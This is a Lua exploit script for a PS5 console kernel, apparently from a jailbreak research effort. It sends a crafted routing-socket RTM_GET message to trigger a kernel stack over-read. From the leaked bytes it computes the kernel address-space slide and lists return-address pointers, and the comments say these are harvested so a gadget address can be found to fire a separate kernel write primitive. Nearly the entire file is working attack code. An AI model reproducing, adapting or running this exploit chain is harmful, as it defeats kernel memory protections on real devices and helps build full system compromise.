-- F12 anchor-harvest: mine the RTM_GET over-read for 14.00 .text return-address pointers.
-- (remote_lua_loader, PS5 Slim 14.00, game pid 114.)
--
-- Finding 15 showed bt's write can't FIRE without a valid 14.00 .text address, and 14.00 RVAs are NOT
-- derivable from the 13.60/14.22 binaries (region-dependent shifts). But F12 already leaks ~0x100B of
-- adjacent KERNEL STACK on-console. Any saved return address in there is a 14.00 .text pointer:
--   RVA_14.00 = leaked_ptr_lo - base_lo   (base_lo = 0x80210000 + slide, from F12).
-- Identifying each return address's call site in the 14.22 db yields a real 14.00 RVA anchor; a few near the
-- F7 gadget (RVA 0x4277a0) pin the local shift -> compute the 14.00 gadget -> fire bt. NON-DESTRUCTIVE.
--
-- Output: per in-image qword in the leaked window -> classify TEXT/DATA/STACK; print TEXT ones with RVA.
-- Plus a raw hex dump of author..author+0x108 for offline frame-chain / call-site matching.
-- Run: python3 send_lua.py 192.168.48.93 9026 f12_mine.lua

syscall.resolve({ getpid = 20, close = 6, socket = 97, setsockopt = 105, write = 4, nanosleep = 240, recvfrom = 29 })

local AF_ROUTE, SOCK_RAW, AF_INET, AF_INET6 = 17, 3, 2, 0x1c
local SOL_SOCKET, SO_USELOOPBACK = 0xffff, 0x40
local RTM_VERSION, RTM_GET = 5, 4
local RTA_DST, RTA_GENMASK, RTA_AUTHOR = 0x1, 0x8, 0x40
local RTM_HDR, MSG_DONTWAIT = 0x98, 0x80
local GUARD_LO = 0x83b5c310
local TEXTBASE_LO = 0x80210000
local TEXT_SPAN   = 0xd00000          -- generous .text size (14.22 LOAD0 = 0xce0000)
local DATA_LO0    = 0x80ef0000        -- rodata/data start (unslid)
local DATA_HI0    = 0x84100000        -- image end (unslid, generous)
local GADGET_RVA  = 0x4277a0

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function rb(p) return num(memory.read_byte(p)) end
local function rd(p) return num(memory.read_dword(p)) end

function main()
  print("[MINE] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))

  local fd = num(syscall.socket(AF_ROUTE, SOCK_RAW, 0))
  if not (fd >= 0 and fd < 0x10000) then print("[MINE] socket FAILED err=" .. errstr()); return end
  local one = memory.alloc(4); memory.write_dword(one, 1)
  syscall.setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, one, 4)

  local dst_off, genmask_off = RTM_HDR, RTM_HDR + 0x10
  local author_off = genmask_off + 0x100
  local msglen = author_off + 0x100
  local msg = memory.alloc(msglen); zero(msg, msglen)
  memory.write_word(msg + 0x00, msglen)
  memory.write_byte(msg + 0x02, RTM_VERSION)
  memory.write_byte(msg + 0x03, RTM_GET)
  memory.write_dword(msg + 0x0c, RTA_DST + RTA_GENMASK + RTA_AUTHOR)
  memory.write_dword(msg + 0x14, 0x13371337)
  memory.write_byte(msg + dst_off + 0x00, 0x10)
  memory.write_byte(msg + dst_off + 0x01, AF_INET)
  memory.write_dword(msg + dst_off + 0x04, 0x0100007f)
  memory.write_byte(msg + genmask_off + 0x00, 0xff)
  memory.write_byte(msg + author_off + 0x00, 0xff)
  memory.write_byte(msg + author_off + 0x01, AF_INET6)

  syscall.write(fd, msg, msglen)
  local ts = memory.alloc(0x10); memory.write_qword(ts, 0); memory.write_qword(ts + 8, 10000000)
  local reply_cap = 0x800
  local reply = memory.alloc(reply_cap)
  local got = -1
  for _ = 1, 6 do
    syscall.nanosleep(ts, 0); zero(reply, reply_cap)
    got = num(syscall.recvfrom(fd, reply, reply_cap, MSG_DONTWAIT, 0, 0))
    if got > 0 then break end
  end
  print("[MINE] recvfrom=" .. got)
  if got <= 0 then print("[MINE] no reply"); syscall.close(fd); return end

  local author = -1
  for i = RTM_HDR, got - 2 do
    if rb(reply + i) == 0xff and rb(reply + i + 1) == AF_INET6 then author = i; break end
  end
  if author < 0 then print("[MINE] AUTHOR not found — over-read did not fire"); syscall.close(fd); return end

  -- slide/base from r15=&guard @ author+0xa8
  local r_lo = rd(reply + author + 0xa8)
  local r_hi = rd(reply + author + 0xac)
  local slide = r_lo - GUARD_LO
  if not (r_hi == 0xffffffff and slide > 0 and slide % 0x10000 == 0) then
    print(string.format("[MINE] slide not recovered (r15=0x%08x%08x) — abort", r_hi, r_lo)); syscall.close(fd); return
  end
  local base_lo = TEXTBASE_LO + slide
  local text_hi = base_lo + TEXT_SPAN
  local data_lo = DATA_LO0 + slide
  local data_hi = DATA_HI0 + slide
  print(string.format("[MINE] slide=0x%x  base=0xffffffff%08x  .text=[%08x,%08x)  predicted F7gadget=0xffffffff%08x",
    slide, base_lo, base_lo, text_hi, base_lo + GADGET_RVA))

  -- classify every qword in the leaked window (byte-granular to catch any alignment)
  local WIN = 0x108
  print("[MINE] --- in-image pointers in leaked window (author+0x00 .. +0x108) ---")
  local seen = {}
  for off = 0, WIN - 8 do
    local hi = rd(reply + author + off + 4)
    if hi == 0xffffffff then
      local lo = rd(reply + author + off)
      if lo ~= 0 and not seen[off .. ":" .. lo] then
        seen[off .. ":" .. lo] = true
        local cls, extra = "?", ""
        if lo >= base_lo and lo < text_hi then
          cls = "TEXT"; extra = string.format("  RVA_14.00=0x%x", lo - base_lo)
        elseif lo >= data_lo and lo < data_hi then
          cls = "DATA"; extra = string.format("  RVA=0x%x", lo - base_lo)
        else
          cls = "stack/heap"
        end
        print(string.format("[MINE]  +0x%03x = 0xffffffff%08x  %-10s%s", off, lo, cls, extra))
      end
    end
  end

  -- raw hex of the window for offline frame-chain / call-site matching
  print("[MINE] --- raw window (qwords, author+off) ---")
  for off = 0, WIN - 8, 8 do
    local lo, hi = rd(reply + author + off), rd(reply + author + off + 4)
    print(string.format("[MINE]  +0x%03x : 0x%08x%08x", off, hi, lo))
  end

  syscall.close(fd)
  print("[MINE] done — collect TEXT lines; match each RVA_14.00's call site in 14.22 to anchor the shift")
end

main()
